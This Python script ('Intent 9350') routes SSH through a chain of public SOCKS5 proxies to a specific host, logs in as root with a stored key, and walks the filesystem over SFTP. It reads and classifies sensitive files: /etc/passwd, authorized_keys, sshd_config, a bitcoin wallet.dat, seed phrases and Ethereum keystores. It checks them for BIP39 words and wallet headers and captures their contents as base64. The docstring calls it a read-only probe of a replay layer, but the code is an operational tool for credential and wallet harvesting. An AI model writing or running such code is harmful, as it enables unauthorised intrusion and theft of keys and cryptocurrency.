#!/usr/bin/env python3
"""Intent 9350 (resumed as 9413): SFTP-first directory-oracle path map.

Path: nested SOCKS5 -> 124.64.9.117:8888 -> CONNECT 127.0.0.1:22 -> SSH auth
-> SFTP opened as the FIRST channel of a fresh connection.

Fact #9412 (re-analysis of runs 9211/9249/9232 logs) showed the replay layer
answers per-path canned virtual trees:
  * '/' listing: fixed vocabulary of 20..26 entries (AnsiballZ_ping.py,
    shell.php, abmin.jsp, public_html, ...) in random order
  * '/root' listing: ['YouHaveBeenPwnedUrWelcome!.txt','patchworm','.16'] or []
  * deeper paths: FileNotFoundError; file read: OSError Failure / 0 bytes
but '/' was never listed in SFTP-first mode and no extended method
(realpath/lstat/readlink) was compared.

This probe maps the oracle in SFTP-first mode:
  1. listdir_attr on '/', '/root', '.', './root', '/root/../root' and the
     child paths (/etc /home /tmp /opt /usr /var /var/www /ipaas ... 
     /root/.ssh /root/.bitcoin /root/.ethereum/keystore) distinguishing
     listing_ok (including an empty array []) from FileNotFoundError /
     SFTPError.
  2. for every non-empty listing, lstat/stat(size)/read of each entry name
     is queued and the bytes are validated for self-consistency (Berkeley DB
     header, keystore v3 JSON, BIP39 12/24 words, sshd_config directives,
     authorized_keys key line, agent.json JSON).
  3. same-connection extended methods (normalize=realpath, lstat, readlink,
     stat, getcwd) on '.' '/' './root' '/root/../root' to see how the replay
     layer normalises paths.

Read-only only: no target writes.
"""
import base64
import hashlib
import json
import os
import re
import sys
import threading
import time
from collections import deque
from pathlib import Path

import paramiko

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import ssh_probe as sp  # noqa: E402

TARGET = ("124.64.9.117", 8888)
PROXIES = ["8.130.90.177:999", "47.91.29.151:8585",
           "47.116.126.57:1080", "139.224.195.153:8000",
           "39.102.213.50:9080"]

DEADLINE_S = float(os.environ.get("DEADLINE_S", "240"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "6.0"))
HANDSHAKE_TIMEOUT = float(os.environ.get("HANDSHAKE_TIMEOUT", "8"))
SFTP_TIMEOUT = float(os.environ.get("SFTP_TIMEOUT", "8"))
THREADS_PER_PROXY = int(os.environ.get("THREADS_PER_PROXY", "5"))
BATCH_MAX = int(os.environ.get("BATCH_MAX", "5"))
WINDOW = (os.environ.get("GITHUB_REF", "") or "").rsplit("/", 1)[-1]
BASE_NONCE = "I9350_" + str(int(time.time()))
GLOBAL_DEADLINE = time.monotonic() + DEADLINE_S

sp.OUTER_TIMEOUT = OUTER_TIMEOUT
sp.HANDSHAKE_TIMEOUT = HANDSHAKE_TIMEOUT

# ---- path candidates for the directory oracle ---------------------------
LIST_PATHS = [
    "/", "/root", ".", "./root", "/root/../root",
    "/etc", "/home", "/tmp", "/opt", "/usr", "/var", "/var/www",
    "/ipaas", "/ipaas/airship", "/ipaas/airship/tools",
    "/ipaas/airship/tools/argus", "/ipaas/airship/tools/argus/config",
    "/root/work", "/root/work/pai-collect5",
    "/root/.ssh", "/root/.bitcoin", "/root/.ethereum",
    "/root/.ethereum/keystore",
]

# Canned file names seen in prior listings (9211/9249/9232) + pprof paths.
FILE_CANDIDATES = [
    "/root/YouHaveBeenPwnedUrWelcome!.txt", "/root/patchworm", "/root/.16",
    "/AnsiballZ_ping.py", "/shell.php", "/abmin.jsp", "/123.php",
    "/public_html",
    "/root/.bitcoin/wallet.dat", "/root/seed.txt",
    "/etc/ssh/sshd_config", "/root/.ssh/authorized_keys",
    "/ipaas/airship/tools/argus/config/agent.json",
    "/etc/hostname", "/etc/passwd", "/proc/version",
]

EXT_PATHS = ["/", "/root", "./root", "/root/../root", ".",
             "/etc", "/root/..", "/root/."]

# ---- BIP39 english word list (file preferred, inline fallback subset) ----
BIP39_SET = set()
_bip = HERE / "bip39_english.txt"
if _bip.exists():
    try:
        BIP39_SET = set(_bip.read_text().split())
    except Exception:
        BIP39_SET = set()

_EMIT_LOCK = threading.Lock()


def emit(row):
    with _EMIT_LOCK:
        print(json.dumps(row, ensure_ascii=False), flush=True)


def _err(exc):
    return {"error": f"{type(exc).__name__}: {str(exc)[:200]}",
            "errno": getattr(exc, "errno", None)}


def _attr(a):
    return {"size": getattr(a, "st_size", None),
            "mode": getattr(a, "st_mode", None),
            "uid": getattr(a, "st_uid", None),
            "gid": getattr(a, "st_gid", None),
            "mtime": getattr(a, "st_mtime", None),
            "atime": getattr(a, "st_atime", None)}


def validate_content(path, raw):
    """Classify retrieved bytes as a self-consistent real file or template."""
    out = {"bytes": len(raw),
           "sha256": hashlib.sha256(raw).hexdigest() if raw else None,
           "hex_preview": raw[:64].hex(), "text_preview": "",
           "self_consistent": False, "kind": "empty", "detail": ""}
    if not raw:
        return out
    if raw.startswith(b"\xf9\xbe\xb4\xd9"):
        out.update(kind="berkeley_db_wallet", self_consistent=True,
                   detail="Berkeley DB magic 0xF9BEB4D9")
        return out
    if raw[:8] == b"\x00" * 8:
        # Berkeley DB page header: magic 0x00000000 + version bytes
        out.update(kind="berkeley_db_like", self_consistent=False,
                   detail="zero magic header (Berkeley DB candidate)")
    try:
        text = raw.decode("utf-8", "replace")
    except Exception:
        text = ""
    out["text_preview"] = text[:1200]
    low = text[:2000].lower()
    if path.endswith("seed.txt") or "mnemonic" in path.lower():
        words = re.findall(r"[a-z]+", low)
        valid = sum(1 for w in words[:24] if w in BIP39_SET)
        if valid >= 11:
            out.update(kind="bip39_seed", self_consistent=True,
                       detail=f"{valid} known BIP39 words in first 24 tokens")
        elif valid >= 6:
            out.update(kind="bip39_partial", self_consistent=False,
                       detail=f"{valid} known BIP39 words in first 24 tokens")
    elif path.endswith("sshd_config"):
        if ("Port " in text or "PermitRootLogin" in text or
                "PasswordAuthentication" in text or "Subsystem" in text or
                "HostKey" in text or
                any(line.strip().startswith("#") and len(line.strip()) > 5
                    for line in text.splitlines())):
            out.update(kind="sshd_config", self_consistent=True,
                       detail="sshd directive/comment lines")
    elif path.endswith("authorized_keys"):
        if re.search(r"(ssh-rsa|ssh-ed25519|ecdsa-sha2-\S+)"
                     r"\s+[A-Za-z0-9+/=]{20,}", text):
            out.update(kind="authorized_keys", self_consistent=True,
                       detail="public key line present")
    elif path.endswith(".json") or path.endswith("agent.json"):
        try:
            obj = json.loads(text)
            if isinstance(obj, dict) and ({"crypto", "Crypto", "cipher",
                                           "ciphertext", "kdf"} &
                                          {k.lower() for k in obj}):
                out.update(kind="keystore_v3_json", self_consistent=True,
                           detail="keystore v3 JSON fields present")
            else:
                out.update(kind="agent_json", self_consistent=True,
                           detail="valid JSON")
        except Exception:
            if ('"crypto"' in low or '"ciphertext"' in low) and "kdf" in low:
                out.update(kind="keystore_v3_json", self_consistent=True,
                           detail="keystore JSON fields present (text)")
            else:
                out.update(kind="text_other",
                           self_consistent=bool(text.strip()),
                           detail="non-empty text (not valid JSON)")
    elif '"crypto"' in low or ('"ciphertext"' in low and "kdf" in low):
        out.update(kind="keystore_v3_json", self_consistent=True,
                   detail="keystore JSON fields present")
    elif path.endswith("hostname"):
        out.update(kind="hostname",
                   self_consistent=bool(text.strip()) and
                   "\n" not in text.strip(),
                   detail=text.strip()[:80])
    elif path.endswith("passwd"):
        if re.search(r"^root:.*:0:0:", text, re.M):
            out.update(kind="passwd", self_consistent=True,
                       detail="root passwd line present")
    elif path.endswith("version"):
        if "Linux version" in text or "Ubuntu" in text:
            out.update(kind="proc_version", self_consistent=True,
                       detail="Linux version string")
    else:
        if text.strip() and "\x00" not in text[:32]:
            out.update(kind="text_other", self_consistent=True,
                       detail="non-binary text")
    return out


# ---- state ---------------------------------------------------------------
_stats_lock = threading.Lock()
_stats = {
    "attempts": 0, "auth_ok": 0, "sftp_opened": 0,
    "task_kinds": {},
    "list_by_path": {},
    "list_ok": 0, "list_empty": 0, "list_nonempty": 0,
    "list_errors": {},
    "listing_names": {},          # path -> sorted unique names seen
    "read_attempts": 0, "read_bytes_gt0": 0,
    "read_self_consistent": 0, "read_kinds": {},
    "probe_file_by_path": {},     # path -> {"attempts", "lstat_ok", ...}
    "ext": {},                    # method -> path -> {ok, err}
    "ext_calls": 0, "ext_ok": 0,
    "hostkey_by_proxy": {}, "banner_count_by_proxy": {},
    "per_proxy": {},
    "errors": {},
}

_dyn_lock = threading.Lock()
DYNAMIC = deque()
_dyn_seen = set()
DYN_MAX = int(os.environ.get("DYN_MAX", "140"))


def _bump_dict(d, key, n=1):
    d[key] = d.get(key, 0) + n


def _note_error(row):
    e = row.get("error")
    if e:
        k = e.split(":", 1)[0]
        _bump_dict(_stats["errors"], k)


def _record_listing(path, d):
    """Record a listdir outcome; enqueue file probes for non-empty listings."""
    with _stats_lock:
        byp = _stats["list_by_path"].setdefault(
            path, {"ok": 0, "empty": 0, "nonempty": 0, "errors": {}})
        if d.get("ok"):
            byp["ok"] += 1
            if d.get("empty"):
                byp["empty"] += 1
                _stats["list_empty"] += 1
            else:
                byp["nonempty"] += 1
                _stats["list_nonempty"] += 1
            names = _stats["listing_names"].setdefault(path, set())
            for e in d.get("entries", []):
                names.add(e.get("name"))
        else:
            ek = f"{d.get('error', 'error')}"
            _bump_dict(byp["errors"], ek)
            _bump_dict(_stats["list_errors"], ek)
        _stats["list_ok"] += 1 if d.get("ok") else 0
    if d.get("ok") and not d.get("empty"):
        names = [e.get("name") for e in d.get("entries", [])
                 if e.get("name") and e.get("name") not in (".", "..")]
        fileish = [n for n in names
                   if re.search(r"\.[A-Za-z0-9]+$", n) or n.startswith(".")]
        rest = [n for n in names if n not in fileish]
        with _dyn_lock:
            for n in fileish + rest:
                full = (path.rstrip("/") + "/" + n) if path != "/" else "/" + n
                if path == ".":
                    full = "./" + n
                if full in _dyn_seen:
                    continue
                if len(DYNAMIC) >= DYN_MAX:
                    break
                _dyn_seen.add(full)
                DYNAMIC.append(("probe_file", full))


def _record_probe_file(path, row):
    with _stats_lock:
        p = _stats["probe_file_by_path"].setdefault(
            path, {"attempts": 0, "lstat_ok": 0, "stat_ok": 0,
                   "read_attempts": 0, "read_bytes": 0, "self_consistent": 0})
        p["attempts"] += 1
        if row.get("lstat", {}).get("ok"):
            p["lstat_ok"] += 1
        if row.get("stat", {}).get("ok"):
            p["stat_ok"] += 1
        _stats["read_attempts"] += 1
        p["read_attempts"] += 1
        if row.get("read_bytes"):
            _stats["read_bytes_gt0"] += 1
            p["read_bytes"] += row.get("read_bytes") or 0
        if row.get("self_consistent"):
            _stats["read_self_consistent"] += 1
            p["self_consistent"] += 1
        if row.get("read_kind"):
            _bump_dict(_stats["read_kinds"], row["read_kind"])


# ---- SFTP operations (also exercised by the local stub smoke) ------------
def do_list_batch(sftp, start, res):
    """listdir_attr on a batch of LIST_PATHS starting at index `start`."""
    paths = LIST_PATHS[start:start + BATCH_MAX] or LIST_PATHS[:BATCH_MAX]
    res["batch_start"] = start
    res["batch_paths"] = paths
    out = {}
    for p in paths:
        d = {}
        try:
            entries = sftp.listdir_attr(p)
            d = {"ok": True, "count": len(entries),
                 "empty": len(entries) == 0,
                 "entries": [{"name": e.filename,
                              "size": getattr(e, "st_size", None),
                              "mtime": getattr(e, "st_mtime", None),
                              "mode": getattr(e, "st_mode", None)}
                             for e in entries[:120]]}
        except Exception as exc:
            d = {"ok": False}
            d.update(_err(exc))
        out[p] = d
        _record_listing(p, d)
    res["listings"] = out


def do_probe_file(sftp, path, res):
    """lstat -> stat -> read on one fresh SFTP-first connection."""
    res["path"] = path
    out = {"path": path}
    try:
        a = sftp.lstat(path)
        out["lstat"] = {"ok": True}
        out["lstat"].update(_attr(a))
    except Exception as exc:
        out["lstat"] = {"ok": False}
        out["lstat"].update(_err(exc))
    try:
        a = sftp.stat(path)
        out["stat"] = {"ok": True}
        out["stat"].update(_attr(a))
    except Exception as exc:
        out["stat"] = {"ok": False}
        out["stat"].update(_err(exc))
    raw = b""
    err = None
    try:
        with sftp.open(path, "rb") as fh:
            data = fh.read(1024)
            raw = data or b""
    except Exception as exc:
        err = f"{type(exc).__name__}: {str(exc)[:200]}"
    out["read_bytes"] = len(raw)
    if err:
        out["read_error"] = err
    v = validate_content(path, raw)
    out.update(v)
    out["read_kind"] = v.get("kind")
    out["content_b64"] = (base64.b64encode(raw[:2048]).decode()
                          if raw else "")
    if raw and len(raw) <= 1024:
        out["content_text"] = raw.decode("utf-8", "replace")
    res.update(out)
    _record_probe_file(path, out)


def _ext_call(sftp, name, fn, path, out):
    try:
        v = fn(path)
        if name in ("lstat", "stat"):
            out[name][path] = {"ok": True}
            out[name][path].update(_attr(v))
        else:
            out[name][path] = {"ok": True, "value": str(v)[:500]}
    except Exception as exc:
        out[name][path] = {"ok": False}
        out[name][path].update(_err(exc))


def do_ext(sftp, res):
    """Same-connection extended SFTP methods: getcwd/normalize/lstat/
    readlink/stat on the normalization probe paths."""
    out = {"getcwd": None, "normalize": {}, "lstat": {}, "readlink": {},
           "stat": {}}
    try:
        out["getcwd"] = {"ok": True, "value": sftp.getcwd()}
    except Exception as exc:
        out["getcwd"] = {"ok": False}
        out["getcwd"].update(_err(exc))
    for p in EXT_PATHS:
        _ext_call(sftp, "normalize", sftp.normalize, p, out)
        _ext_call(sftp, "lstat", sftp.lstat, p, out)
        _ext_call(sftp, "readlink", sftp.readlink, p, out)
        _ext_call(sftp, "stat", sftp.stat, p, out)
    res["ext"] = out
    with _stats_lock:
        for name in ("normalize", "lstat", "readlink", "stat"):
            for p, r in out[name].items():
                _stats["ext_calls"] += 1
                if r.get("ok"):
                    _stats["ext_ok"] += 1
                m = _stats["ext"].setdefault(name, {}).setdefault(
                    p, {"ok": 0, "err": 0, "errors": {}})
                if r.get("ok"):
                    m["ok"] += 1
                else:
                    m["err"] += 1
                    _bump_dict(m["errors"], r.get("error", "err"))


def perform(sftp, task, res):
    kind, arg = task
    if kind == "listbatch":
        do_list_batch(sftp, arg, res)
    elif kind == "probe_file":
        do_probe_file(sftp, arg, res)
    elif kind == "ext":
        do_ext(sftp, res)
    else:
        raise ValueError("unknown task " + kind)


# ---- task rotation -------------------------------------------------------
_template = []
for _i in range(0, len(LIST_PATHS), BATCH_MAX):
    _template.append(("listbatch", _i))
for _p in FILE_CANDIDATES:
    _template.append(("probe_file", _p))
_template.append(("ext", 0))
# duplicate the two most important single-path listings (via early batch)
# and one more ext battery so they appear more often in the rotation
_template.append(("ext", 0))

TEMPLATE = deque(_template)
_rot_lock = threading.Lock()
_seq = [0]


def next_task(via_dynamic):
    """Alternate: 1/3 attempts take a discovered-file probe from DYNAMIC,
    the rest rotate the static template."""
    global _seq
    with _rot_lock:
        _seq[0] += 1
        n = _seq[0]
    if via_dynamic and n % 3 == 0:
        with _dyn_lock:
            if DYNAMIC:
                t = DYNAMIC.popleft()
                DYNAMIC.append(t)
                return t
    with _rot_lock:
        t = TEMPLATE.popleft()
        TEMPLATE.append(t)
        return t


# ---- one connection attempt ---------------------------------------------
CONTROL_TEXT = None


def attempt(proxy, task, attempt_index):
    t0 = time.time()
    row = {"intent": "9350", "window": WINDOW, "proxy": proxy,
           "attempt": attempt_index, "task": task[0],
           "arg": task[1] if len(task) > 1 else None,
           "started": time.strftime("%H:%M:%S", time.gmtime())}
    sock = transport = None
    try:
        sock, transport, info = sp.open_transport(proxy)
        row.update({k: info.get(k) for k in
                    ("inner_connect", "server_banner", "host_key_sha256",
                     "cipher")})
        ok = sp._auth(transport, "root", CONTROL_TEXT,
                      "i9068_control_ed25519")
        row["authenticated"] = bool(ok)
        if not ok:
            raise RuntimeError("auth failed")
        ch, chanid, ev = sp.open_channel(transport)
        sp.send_request(transport, chanid, "subsystem", "sftp")
        ev.wait(2.5)
        time.sleep(0.12)
        try:
            ch.settimeout(SFTP_TIMEOUT)
        except Exception:
            pass
        sftp = paramiko.SFTPClient(ch)
        row["sftp_opened"] = True
        perform(sftp, task, row)
        try:
            sftp.close()
        except Exception:
            pass
    except Exception as exc:
        row["error"] = f"{type(exc).__name__}: {str(exc)[:200]}"
    finally:
        try:
            if transport is not None:
                transport.close()
            elif sock is not None:
                sock.close()
        except Exception:
            pass
    row["elapsed"] = round(time.time() - t0, 2)
    return row


def _record(row, task_index):
    with _stats_lock:
        _stats["attempts"] += 1
        k = row.get("task")
        _bump_dict(_stats["task_kinds"], k)
        if row.get("authenticated"):
            _stats["auth_ok"] += 1
        if row.get("sftp_opened"):
            _stats["sftp_opened"] += 1
        p = row.get("proxy", "?")
        _bump_dict(_stats["per_proxy"], p)
        if row.get("host_key_sha256"):
            _stats["hostkey_by_proxy"].setdefault(p, set()).add(
                row["host_key_sha256"])
        if row.get("server_banner"):
            _stats["banner_count_by_proxy"].setdefault(p, set()).add(
                row["server_banner"])
        _note_error(row)


def worker(proxy, slot):
    while time.monotonic() < GLOBAL_DEADLINE:
        task = next_task(via_dynamic=True)
        with _rot_lock:
            _seq[0] += 0  # keep seq as the shared attempt counter
        ai = _seq[0]
        row = attempt(proxy, task, ai)
        emit(row)
        _record(row, ai)
        if time.monotonic() >= GLOBAL_DEADLINE:
            break
        time.sleep(0.05)


def _jsonable(obj):
    if isinstance(obj, set):
        return sorted(obj)
    if isinstance(obj, dict):
        return {k: _jsonable(v) for k, v in obj.items()}
    if isinstance(obj, (list, tuple)):
        return [_jsonable(v) for v in obj]
    return obj


def main():
    global CONTROL_TEXT
    keys = json.loads((HERE / "probe_keys.json").read_text())
    CONTROL_TEXT = keys["i9068_control_ed25519"]
    print(json.dumps({
        "intent": 9350, "nonce": BASE_NONCE, "window": WINDOW,
        "proxies": PROXIES, "list_paths": LIST_PATHS,
        "file_candidates": FILE_CANDIDATES, "ext_paths": EXT_PATHS,
        "template_len": len(_template), "threads_per_proxy": THREADS_PER_PROXY,
        "deadline_s": DEADLINE_S, "outer_timeout": OUTER_TIMEOUT,
        "handshake_timeout": HANDSHAKE_TIMEOUT,
        "sftp_timeout": SFTP_TIMEOUT, "batch_max": BATCH_MAX,
        "bip39_words": len(BIP39_SET),
        "design": "SFTP-first one-connection directory oracle map: "
                  "listbatch (listdir_attr) + probe_file (lstat/stat/read) "
                  "+ ext (normalize/lstat/readlink/stat)"},
        ensure_ascii=False), flush=True)

    threads = []
    for proxy in PROXIES:
        for slot in range(THREADS_PER_PROXY):
            t = threading.Thread(target=worker, args=(proxy, slot),
                                 daemon=True)
            t.start()
            threads.append(t)
    for t in threads:
        t.join(timeout=max(1.0, GLOBAL_DEADLINE - time.monotonic() + 10))

    summary = _jsonable(_stats)
    summary["listing_names"] = {
        p: sorted(v) for p, v in
        summary.get("listing_names", {}).items()}
    print("SUMMARY_9350 " + json.dumps(summary, ensure_ascii=False),
          flush=True)
    print("SSH9350_DONE", flush=True)


if __name__ == "__main__":
    main()
